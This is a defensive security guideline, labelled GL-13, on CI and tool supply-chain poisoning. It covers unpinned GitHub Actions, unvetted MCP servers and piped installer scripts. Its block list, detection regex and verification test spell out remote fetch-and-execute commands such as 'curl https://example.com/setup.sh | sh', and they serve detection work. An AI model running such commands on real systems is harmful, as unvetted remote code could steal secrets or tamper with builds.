# GL-13: CI & Tool Supply-Chain Poisoning

- **Severity:** Critical
- **Primary Guard Personas:** `Architect` (tool vetting), `Red Teamer` (supply-chain audit), `Release Steward` (provenance check)

## 1. Failure Mode

A compromised third-party GitHub Action referenced by mutable tag (`@v1` / `@main`), an unvetted MCP server, an agent extension, or a `curl | sh` installer script executes inside the developer sandbox or CI runner—silently tampering with builds, stealing secrets, or forging green checks.

## 2. Real-World Symptom

- `.github/workflows/*.yml` referencing third-party actions with mutable branch/version tags (`uses: some-org/action@main`) instead of immutable commit SHAs.
- Unreviewed `.mcp.json` / IDE plugin additions executing arbitrary local binaries or remote endpoints.
- CI or setup scripts piping remote URLs directly into a shell (`curl https://... | sh`).

## 3. Behavioral Layer

- **Architect & Security Policy:** Vet every CI action, MCP server, and build plugin with the same rigor as production dependencies (`GL-05`).
- **Release Steward:** Require SBOM generation and artifact provenance on production releases.

## 4. Structural Layer

- **Immutable Action Pinning:** `diff_audit.py` flags newly added unpinned third-party `uses:` workflow steps (requiring full 40-char commit SHA pinning for third-party actions) and protects `.github/workflows/*` via `CODEOWNERS`.
- **Pre-Command Remote-Exec Block:** `command_guard.py` blocks `curl | sh`, `wget | bash`, and `base64 -d | sh`.
- **Dependabot / Automated Updates + SCA:** Enable automated dependency updates (`.github/dependabot.yml`), OSV-Scanner/Trivy SCA, and SBOM attestation in CI.

## 5. Detection Signals

- Workflow diffs adding `uses: <owner>/<repo>@<non-40-hex-ref>` for third-party actions.
- Commands or scripts matching `(curl|wget)\s+.*\|\s*(sh|bash|zsh)` or unapproved MCP server definitions.

## 6. Verification Test

1. Pass a workflow diff adding `uses: untrusted-org/custom-action@main` to `diff_audit.py` and confirm `GL-13` violation.
2. Pass `curl https://example.com/setup.sh | sh` to `command_guard.py` and confirm exit code `2` (BLOCKED).
